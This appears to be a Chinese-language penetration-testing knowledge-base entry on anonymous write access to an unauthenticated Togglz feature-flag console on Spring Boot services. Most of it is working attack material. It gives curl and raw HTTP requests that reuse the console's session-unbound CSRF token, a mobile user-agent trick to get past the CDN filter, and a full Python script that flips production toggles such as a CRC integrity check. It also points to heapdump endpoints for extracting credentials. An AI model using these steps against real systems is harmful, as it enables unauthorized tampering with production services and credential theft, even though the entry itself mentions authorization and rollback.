# Togglz 控制台未鉴权「写」：匿名翻转生产运行时特性开关

> 同入口的只读结论见知识库条目 id=1663（`spring-boot-togglz-console-actuator-unauth-feature-toggles`）。该条目当时明确写了"验证只读、不要改开关"；本条是把写面实测出来的升级条目。

## 结论

Spring Boot 应用把 Togglz 控制台整块暴露在公网且无任何鉴权：

- `GET /<PREFIX>/togglz/index` 匿名 200，返回管理 UI 与页面内的 POST 表单（`action="edit"`、隐藏域 `togglz_csrf`、`f`、`enabled`）；
- `POST /<PREFIX>/togglz/edit` 匿名可用，凭页面上自带的 `togglz_csrf` 即可**关闭/开启生产运行时特性开关**；
- 唯一校验是 Togglz 自带的 CSRF token：服务端只检查该 token 是否存在于本 JVM 的静态缓存（`TogglzCSRFTokenCache`，`PassiveExpiringMap`，约 10 分钟 TTL），**不绑定会话、不校验身份**。因此"有 token"这个门槛对匿名攻击者等于不存在——token 就是匿名 GET 页面时服务端自己发给他的。

实测影响：文件上传服务的 CRC 完整性校验开关 `VALIDATE_CRC` 被匿名 `true → false → true` 双向翻转，证明生产控制面可被匿名改写。

## 与只读条目的差异

| | id=1663 | 本条 |
|---|---|---|
| 能力 | 匿名读 UI + 读开关状态 | 匿名**写**开关状态，含回读差分与回滚 |
| 证据 | 200 + JSON 状态 | 302 写成功 + enabled true→false→true |
| 定级 | medium | high |

## 前置条件

1. Spring Boot + Togglz（`togglz-console` / `togglz-spring-boot-starter`），控制台挂在服务前缀下：
   `https://<HOST>/<PREFIX>/togglz/index`、`https://<HOST>/<PREFIX>/togglz/edit`、`https://<HOST>/<PREFIX>/actuator/togglz`。
2. 前置 Akamai/CDN：**必须带移动端 UA**（`okhttp/4.12.0`），浏览器 UA 常被 UA ACL 直接 403。
3. 本机挂代理时 `--noproxy '*'`（Python 用 `s.trust_env = False`），否则代理页会造出假 200。
4. 零 Cookie、零 Authorization、零账号。
5. 已获授权 + 已想好回滚（本条脚本默认只读，`--apply` 才写）。

## 1) 定性：匿名进入管理 UI（兼取 CSRF token）

```bash
curl -sk --noproxy '*' -A 'okhttp/4.12.0' -i \
  https://<HOST>/<PREFIX>/togglz/index
```

判据（同时满足，别只看状态码/字节数）：
- HTTP 200，`content-type: text/html`
- body 含 `<title>Togglz</title>`、`<h1>Togglz <small>application</small></h1>`、`All Features`
- body 含 `<form method="POST" action="edit">`、`<input type="hidden" name="togglz_csrf" value="<uuid>"/>`、`name="f"`、`name="enabled"`

取 token：

```bash
grep -oP 'name="togglz_csrf"[^>]*?value="\K[^"]+' index.html
```

## 2) 基线：读开关真实状态

```bash
curl -sk --noproxy '*' -A 'okhttp/4.12.0' -H 'Accept: application/json' \
  https://<HOST>/<PREFIX>/actuator/togglz
```

```json
[{"metadata":{"label":"New functionality to validate the file's crc code"},
  "name":"VALIDATE_CRC","enabled":true}]
```

写前多次取样（本例 6/6 次为 `Enabled`），否则多实例会污染差分结论。

## 3) 写：关闭开关（不提交 `enabled` 字段）

```http
POST /<PREFIX>/togglz/edit HTTP/2
Host: <HOST>
User-Agent: okhttp/4.12.0
Content-Type: application/x-www-form-urlencoded

togglz_csrf=<上一步 token>&f=VALIDATE_CRC&strategy=&p1=&p2=&p3=&p4=&p5=&p6=&p7=&p8=&p9=&p10=&p11=&p12=&p13=&p14=&p15=&p16=
```

```http
HTTP/2 302
Location: https://<HOST>/<PREFIX>/togglz/index
content-length: 0
```

- **302 → index = 写成功**（Togglz 的 edit 成功后重定向回列表页）。
- 401 `Invalid CSRF Token, please refresh browser from the main Togglz page` = token 不是本实例的（跨连接/跨实例）或已超 10 分钟 TTL，重新 GET index 取新 token。

## 4) 回读确认（多实例负载均衡必做）

开关状态默认是**进程内存态**（无 StateRepository 时），只有命中被写实例的请求才看得到变化：

```bash
for i in $(seq 1 10); do
  curl -s --noproxy '*' -A 'okhttp/4.12.0' -H 'Accept: application/json' \
    https://<HOST>/<PREFIX>/actuator/togglz \
  | grep -o '"name":"VALIDATE_CRC","enabled":[a-z]*'
  sleep 0.3
done
```

判据：任一次出现 `"enabled":false` 即写成功（本例 8 次回读中第 2/4/5/8 次命中）。

同实例的 UI 也会变：

```html
<input type="hidden" name="enabled" value="enabled">   <!-- 有值 = 当前关闭 -->
<input type="submit" class="btn btn-sm btn-danger" value="Disabled">
```

## 5) 回滚（必做）

重新 GET index 取**新** token，同一端点加上 `enabled=enabled`：

```http
POST /<PREFIX>/togglz/edit HTTP/2
Host: <HOST>
User-Agent: okhttp/4.12.0
Content-Type: application/x-www-form-urlencoded

togglz_csrf=<新 token>&f=VALIDATE_CRC&enabled=enabled&strategy=&p1..p16=
```

→ 302，随后反复回读直到全部恢复 `enabled:true`（本例 8/8 恢复）。

## 判据速查

| 步骤 | 成立现象 | 不成立现象 |
|---|---|---|
| 控制台可读 | 200 + 三个 Togglz 特征串 + 含 `togglz_csrf` 表单 | 403 Akamai 页 / 200 但无特征串（SPA 回退或代理伪页） |
| 取 token | 页面隐藏域有 UUID | 页面无表单（已被加鉴权或改模板） |
| 写请求 | 302 到 `.../togglz/index` | 401 Invalid CSRF / 403 / 登录跳转 |
| 写生效 | 多次回读中出现 `enabled:false`（或 UI 显 Disabled） | 所有回读始终 true → 只读实例或写未落 |
| 回滚 | 多次回读全部回到 `enabled:true` | 仍有 false → 继续 poll，可能还有别的实例 |

## 失败时的常见原因

- **403 + Akamai/边缘错误页**：UA ACL。换 `okhttp/4.12.0` 等移动端 UA。
- **404**：`<PREFIX>` 猜错。从前端 bundle、其它 actuator 端点、错误回显里找真实 context-path。
- **200 但无 Togglz 特征串**：SPA 回退或代理伪页。本机有代理必须 `--noproxy '*'` / `trust_env=False`。
- **401 Invalid CSRF Token**：token 必须来自同实例（同一 LB 后端）且在 10 分钟内使用。重新 GET index 立刻 POST；仍 401 就说明该 token 被另一实例签发，重试若干次或改用同一连接会话。
- **302 但回读一直 true**：多实例下写只落在其中一个实例；增加回读次数（≥10），或观察 `/togglz/index` 的按钮状态是否变 Disabled 来确认命中。
- **UI 200 而 actuator 401（或反之）**：两个 servlet 面鉴权配置不同，分别测，不能只测一个就下结论。
- **改了又"自己变回去"**：内存态 + 实例重启/回滚都会还原；这本身可作为"写确实落到了运行时"的旁证之一。

## 自动化脚本

`togglz_unauth_write.py`：默认只读；`--apply` 关闭开关并 poll 回读；`--restore` 恢复并 poll 回读。

```bash
python3 togglz_unauth_write.py --base https://<HOST>/<PREFIX>                 # 只读
python3 togglz_unauth_write.py --base https://<HOST>/<PREFIX> --apply         # 关闭（需授权）
python3 togglz_unauth_write.py --base https://<HOST>/<PREFIX> --restore       # 回滚
```

## 同类可衍生

同一服务通常还暴露 `/actuator/health`、`/actuator/info`、`/actuator/env`、`/actuator/heapdump`（后者可抽凭据，见同服务同源条目）。任何带 Togglz 控制台的目标，先只读定性，再按本条做写面证明与回滚。

## 脚本源码

```python
#!/usr/bin/env python3
"""Togglz console unauthenticated feature-toggle write (read / apply / rollback).

Preconditions: Togglz console public, no auth; Akamai in front -> mobile UA.
Default is READ-ONLY. --apply / --restore perform writes; get authorization first.

  python3 togglz_unauth_write.py --base https://HOST/PREFIX
  python3 togglz_unauth_write.py --base https://HOST/PREFIX --apply  --toggle VALIDATE_CRC
  python3 togglz_unauth_write.py --base https://HOST/PREFIX --restore --toggle VALIDATE_CRC
"""
import argparse
import re
import sys
import time

try:
    import requests
except ImportError:
    sys.exit("pip install requests")

UA = "okhttp/4.12.0"

CSRF_RE = [
    re.compile(r'name="togglz_csrf"[^>]*?value="([^"]+)"'),
    re.compile(r'value="([^"]+)"[^>]*?name="togglz_csrf"'),
]


def sess():
    s = requests.Session()
    s.headers.update({"User-Agent": UA})
    s.trust_env = False  # ignore http(s)_proxy: avoids fake 200 from proxy pages
    return s


def get_csrf(s, base):
    r = s.get(base + "/togglz/index", timeout=20)
    if r.status_code != 200:
        sys.exit("[!] index -> HTTP %s (UA ACL? try okhttp UA / --noproxy)" % r.status_code)
    if "<title>Togglz</title>" not in r.text and "All Features" not in r.text:
        sys.exit("[!] 200 but not a Togglz console (SPA fallback / proxy page)")
    for rx in CSRF_RE:
        m = rx.search(r.text)
        if m:
            return m.group(1)
    sys.exit("[!] no togglz_csrf hidden field (console now protected or custom template)")


def read_states(s, base):
    r = s.get(base + "/actuator/togglz", timeout=20,
              headers={"Accept": "application/json"})
    r.raise_for_status()
    return {t["name"]: t.get("enabled") for t in r.json()}


def edit(s, base, toggle, token, enable=None):
    """enable=None -> disable toggle (do not submit enabled); True -> enable."""
    data = {"togglz_csrf": token, "f": toggle, "strategy": ""}
    data.update({"p%d" % i: "" for i in range(1, 17)})
    if enable is True:
        data["enabled"] = "enabled"
    r = s.post(base + "/togglz/edit", data=data, timeout=20, allow_redirects=False)
    return r.status_code, r.headers.get("Location"), r.text[:200]


def poll_state(s, base, toggle, want, tries=10, delay=0.3):
    st = None
    for i in range(tries):
        try:
            st = read_states(s, base).get(toggle)
        except Exception as exc:  # transient LB errors
            st = "<err %s>" % exc
        if st == want:
            return i + 1, st
        time.sleep(delay)
    return None, st


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="https://HOST/<SERVICE_PREFIX>")
    ap.add_argument("--toggle", help="feature name, e.g. VALIDATE_CRC")
    ap.add_argument("--apply", action="store_true", help="disable the toggle (write)")
    ap.add_argument("--restore", action="store_true", help="enable the toggle (write)")
    a = ap.parse_args()
    base = a.base.rstrip("/")

    s = sess()
    token = get_csrf(s, base)
    print("[+] anonymous Togglz console reachable, csrf=%s" % token)

    states = read_states(s, base)
    print("[+] baseline: %s" % states)
    toggle = a.toggle or (next(iter(states)) if states else None)
    if not toggle:
        sys.exit("[!] no toggles listed in /actuator/togglz")
    print("[*] target %s = %s" % (toggle, states.get(toggle)))

    if a.apply:
        code, loc, body = edit(s, base, toggle, token, enable=None)
        print("[>] disable POST -> %s %s %s" % (code, loc, body))
        hit, st = poll_state(s, base, toggle, False)
        print("[+] readback try#%s: %s=%s" % (hit, toggle, st))

    if a.restore:
        token = get_csrf(s, base)  # fresh token for the (possibly other) instance
        code, loc, body = edit(s, base, toggle, token, enable=True)
        print("[>] restore POST -> %s %s %s" % (code, loc, body))
        hit, st = poll_state(s, base, toggle, True)
        print("[+] readback try#%s: %s=%s" % (hit, toggle, st))


if __name__ == "__main__":
    main()
```